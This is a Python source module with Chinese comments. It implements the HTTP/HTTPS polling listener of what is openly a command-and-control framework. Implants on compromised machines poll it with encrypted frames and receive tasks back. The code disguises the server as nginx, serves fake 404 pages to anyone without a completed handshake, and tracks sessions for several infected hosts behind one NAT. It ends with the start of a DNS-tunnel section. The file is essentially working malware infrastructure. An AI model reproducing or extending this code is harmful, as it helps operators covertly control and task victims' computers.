# -*- coding: utf-8 -*-
"""HTTP / HTTPS 握手轮询监听器（自 listeners.py 拆出，1.0.8）。"""
from .common import *  # noqa: F401,F403
from .common import read_hello  # noqa: F401



# ------------------------------------------------------------------ HTTP 轮询 --
class _ExclusiveHTTPServer(ThreadingHTTPServer):
    """端口复用策略按平台区分（Windows 与 Linux 语义相反）。

    Windows 的 SO_REUSEADDR 允许第二个进程 bind 同一地址端口，内核把新
    连接随机分给其中一个。两个 serve 实例并存时，植入体会连到「不是自己
    握手状态」的那个，握手直接失败，所以 Windows 必须关掉。

    Linux 的 SO_REUSEADDR 只允许复用 TIME_WAIT 状态的端口，不会允许
    两个进程同时 listen。关掉它的唯一后果是：重启服务时旧连接还在
    TIME_WAIT（60 秒），bind 直接 EADDRINUSE，部署到服务器后表现为
    「改完代码重启就起不来，等一分钟又好了」，排查成本极高。
    """

    allow_reuse_address = (os.name != "nt")
    daemon_threads = True
    # 每个连接一个线程，必须有上限：慢连接 / 连接洪水不能无限起线程。
    # 超限时直接关闭新连接，不排队；正常载荷轮询远低于这个数。
    request_cap = 256

    def __init__(self, *args, **kwargs):
        self._req_slots = threading.BoundedSemaphore(self.request_cap)
        ThreadingHTTPServer.__init__(self, *args, **kwargs)

    def process_request(self, request, client_address):
        if not self._req_slots.acquire(blocking=False):
            try:
                self.shutdown_request(request)
            except Exception:
                pass
            return
        try:
            ThreadingHTTPServer.process_request(self, request, client_address)
        except Exception:
            self._req_slots.release()
            raise

    def process_request_thread(self, request, client_address):
        try:
            ThreadingHTTPServer.process_request_thread(self, request, client_address)
        finally:
            self._req_slots.release()


class HttpListener:
    """极简 HTTP 传输。

    植入体每轮:
        POST <uri_poll>   body = 加密封帧（内含 POLL 或 REGISTER）
        响应             body = 若干加密封帧拼接（内含 TASK）
    握手单独走 POST /__yj_hs，避免每次轮询重算。

    为何不依赖 Cookie: 部分企业代理会剥离/改写 Cookie；用 build_id 派生
    的 session 标识放在请求头里更稳，且服务端仍以 AEAD 认证为准。
    """

    def __init__(self, server, host, port, ssl_ctx=None):
        self.server = server
        self.host = host
        self.port = port
        self.ssl_ctx = ssl_ctx
        self._httpd = None
        self._thread = None
        self.scheme = "https" if ssl_ctx else "http"

    def start(self):
        listener = self

        class Handler(BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"
            server_version = "nginx"
            sys_version = ""

            def log_message(self, *a):
                pass

            # 单请求体上限 1 MiB。原实现直接 int(Content-Length) 后
            # rfile.read(n)：负数会读到 EOF 前全部字节，超大值会让
            # 慢速客户端占着线程持续吃内存（HTTP 监听器是 threading，
            # 一个连接一个线程）。正常轮询/分片帧远小于 1 MiB。
            MAX_BODY = 1024 * 1024
            timeout = 20        # StreamRequestHandler.setup 会据此设 socket 超时

            def _read_body(self):
                raw = self.headers.get("Content-Length") or 0
                try:
                    n = int(raw)
                except (TypeError, ValueError):
                    raise ValueError("Content-Length 非整数")
                if n < 0:
                    raise ValueError("Content-Length 为负")
                if n > self.MAX_BODY:
                    raise ValueError("Content-Length 超限")
                return self.rfile.read(n) if n else b""

            def do_GET(self):
                self._dispatch()

            def do_POST(self):
                self._dispatch()

            def _dispatch(self):
                try:
                    body = self._read_body()
                except Exception:
                    # 体积/长度非法时不能只回 400 就继续复用连接
                    # 剩下的字节还留在 socket 里，keep-alive 上下一个
                    # 请求会从半截数据开始解析，表现成一串莫名 400。
                    self.close_connection = True
                    try:
                        self.send_error(400)
                    except Exception:
                        pass
                    return
                try:
                    status, payload = listener.handle_request(
                        self.path, dict(self.headers), body,
                        self.client_address[0])
                except Exception:
                    status, payload = 500, b""
                self.send_response(status)
                self.send_header("Content-Type", "application/octet-stream")
                self.send_header("Content-Length", str(len(payload)))
                self.send_header("Cache-Control", "no-store")
                self.end_headers()
                if payload:
                    self.wfile.write(payload)

        httpd = _ExclusiveHTTPServer((self.host, self.port), Handler)
        httpd.daemon_threads = True
        if self.ssl_ctx:
            httpd.socket = self.ssl_ctx.wrap_socket(httpd.socket, server_side=True)
        self._httpd = httpd
        self._thread = threading.Thread(target=httpd.serve_forever, daemon=True)
        self._thread.start()
        return httpd

    def stop(self):
        if self._httpd:
            self._httpd.shutdown()

    # -------------------------------------------------------------- 请求处理 --
    def handle_request(self, path, headers, body, ip):
        srv = self.server
        cfg = srv.cfg

        # 1) 握手
        if path.rstrip("/") in ("/__yj_hs", "/__yj/handshake"):
            # 长度按版本判定，不能写死 Handshake.HELLO_LEN。
            # HTTP 这边载荷是把整个 HELLO 塞在 body 里一次发完的，所以
            # 收到多少字节就是多少，直接按版本校验即可；写死 83 会让
            # 线上所有 v2 载荷的握手全部 400，等于升级服务端之后
            # 老载荷集体失联。
            ver = Handshake.peek_version(body)
            if len(body) != Handshake.hello_len_for(ver):
                return 400, b""
            try:
                ack, ch, build_hex, host_hex = srv.accept_hello(body, ip, "http")
            except ProtocolError:
                return 403, b""
            # v3 载荷的会话名由 host_uid 派生（sid3），v2 仍是按 build_id。
            # 必须和植入体自己算出来的一致：HTTP 轮询靠 X-Yj-Session 找回
            # 自己的会话，同 NAT 两台机器若都叫 base_sid，数据帧阶段就分不出
            # 是谁的轮询，后一台会把前一台的通道顶掉。
            from ...common.protocol import session_id_for_host
            base_sid = session_id_for(bytes.fromhex(build_hex))
            sid = base_sid
            if host_hex:
                sid = session_id_for_host(bytes.fromhex(build_hex),
                                          bytes.fromhex(host_hex))
            # 找会话的键是「植入体自报的名字 + 来源 IP」。
            #
            # 植入体的名字只由 build_id（v3 再拌 host_uid）算出，两台跑同一份
            # payload 的机器名字可能一样。只 get(sid) 的话第二台会拿到第一台
            # 的会话对象，把它的 pending 通道和 ip 覆盖掉，第一台此后每次
            # 轮询都解密失败、被静默丢弃——控制台里只剩最后上线的那一台。
            #
            # 同一个 NAT 出口后面的两台机器连 IP 都一样，by_alias 也分不开，
            # 这时要靠 host_uid：v3 载荷在握手 body 里就带上了，比 REGISTER
            # 早一个请求，正好赶上建会话这个时点。
            sess = srv.registry.by_host(host_hex, ip, build_hex) if host_hex else None
            if sess is not None and sess.transport not in ("http", "https"):
                sess = None
            if sess is None:
                sess = srv.registry.by_alias(sid, ip)
            if sess is not None and host_hex and sess.host_uid \
                    and sess.host_uid != host_hex:
                # 同名同 IP 但主机指纹不同：同 NAT 后面的另一台机器，不能
                # 复用它的会话，否则 pending_channel 会把先上线的通道顶掉。
                sess = None
            if sess is not None and sess.transport not in ("http", "https"):
                # 同一 build 却在别的传输上跑（先投了 TCP 样本又投 HTTP
                # 样本）。不能复用：换掉 channel 会让 TCP 那条长连接的
                # 下一帧解密失败，表现为「会话还在但命令全超时」。
                sess = None
            if sess is None:
                cand = srv.registry.get(sid)
                if cand is not None and cand.transport in ("http", "https") \
                        and cand.ip == ip \
                        and (not host_hex or not cand.host_uid
                             or cand.host_uid == host_hex):
                    sess = cand
            if sess is None:
                # 名字被另一台占着（同 build 不同 IP / 同 build 同机又跑 TCP）
                # 就派生第二个名字。不能用同一个 sid 建新会话：
                # registry.add 是往 dict 里塞，同键会把那台真在跑的会话
                # 整个顶掉。
                new_sid = sid
                if srv.registry.get(new_sid) is not None:
                    new_sid = session_id_for_ip(bytes.fromhex(build_hex), ip)
                if srv.registry.get(new_sid) is not None:
                    import uuid
                    new_sid = uuid.uuid4().hex[:16]
                    while srv.registry.get(new_sid) is not None:
                        new_sid = uuid.uuid4().hex[:16]
                sess = Session(new_sid)
                # 未完成加密首帧验证前不占「存活会话」名额；首帧解密后
                # core.handle → registry.touch 才置 alive=True。
                sess.alive = False
                sess.build_id = build_hex
                sess.transport = "http"
                sess.ip = ip
                sess.alias = sid
                sess.host_uid = host_hex
                # 注册失败（容量满）必须显式回绝。
                #
                # 不能忽略返回值：会话没进注册表却照样返回 200 + ack，
                # 植入体认为握手成功，随后每次轮询带 X-Yj-Session 来找，
                # registry.get 永远 None，一路 404。
                # 回 503 让它走重连退避。
                if not srv.registry.add(sess):
                    return 503, b"<html><body>Service Unavailable</body></html>"
            # 不直接覆盖 sess.channel：同 TCP，握手只证明服务端持有 psk。
            # HTTP 是轮询式，没有长连接可挂，pending 的验证发生在下一帧
            # 解封时（见下面的数据帧分支）——那一帧若能用新 ch 解开，
            # 才把它升级为正式通道。
            sess.pending_channel = ch
            sess.transport = "http"
            sess.ip = ip
            if host_hex:
                sess.host_uid = host_hex
            sess.last_seen = time.time() * 1000
            srv.store.log("info", sess.id, "HTTP 握手 %s" % ip)
            return 200, ack

        # 2) 数据帧
        sess_id = headers.get("X-Yj-Session") or headers.get("x-yj-session")
        sess = srv.registry.get(sess_id) if sess_id else None
        if sess is not None and sess.ip and sess.ip != ip:
            # 同名会话属于另一台机器（同一份 payload 的确定性 sid 相同），
            # 不能拿它的通道解这一帧——序号会对不上，两台的轮询互相踩。
            sess = None
        if sess is None and sess_id:
            # 会话被 rekey 过（同一 build 的另一台机器上线时换过 id），
            # 植入体手里还是老名字。按「老名字 + 同 IP」认回来。
            sess = srv.registry.by_alias(sess_id, ip)
        if not sess or (not sess.channel and not sess.pending_channel):
            # 未握手：返回伪装内容
            return 404, b"<html><body>404 Not Found</body></html>"
        # 植入体发来的是完整帧（4 字节长度 + 密文），先解帧再解密
        frames = FrameReader().feed(body)
        if not frames:
            return 400, b""
        sess.last_seen = time.time() * 1000
        srv.registry.touch(sess.id)
        resp = []
        # 串行化整段「解密 → 分派 → 加密」。并发轮询下 SecureChannel 的
        # 序号状态不是原子的，两条请求同时处理同一帧会让同一条命令被执行
        # 两次（详见 registry.Session.io_lock 的注释）。
        with sess.io_lock:
            for sealed in frames:
                # 先试 pending：能解开说明握手方确实持有 psk，升级为正式通道。
                # 解不开就退回老通道（真载荷的后续轮询仍走老通道）。
                ch = sess.pending_channel
                pt = None
                if ch is not None:
                    try:
                        pt = ch.open(sealed)
                    except ProtocolError:
                        pt = None
                if pt is None:
                    ch = sess.channel
                    if ch is None:
                        continue
                    try:
                        pt = ch.open(sealed)
                    except ProtocolError:
                        continue
                if ch is sess.pending_channel:
                    sess.channel = ch
                    sess.pending_channel = None
                try:
                    env = parse_envelope(pt)
                except ProtocolError:
                    continue
                resp.extend(srv.handle(sess, env))
            blob = b"".join(sess.channel.seal(r) for r in resp)
        return 200, blob


# ------------------------------------------------------------------ DNS 隧道 --
def _b32(raw: bytes) -> str:
    return base64.b32encode(raw).decode("ascii").lower().rstrip("=")


def _unb32(txt: str) -> bytes:
    s = txt.upper()
    return base64.b32decode(s + "=" * ((-len(s)) % 8))
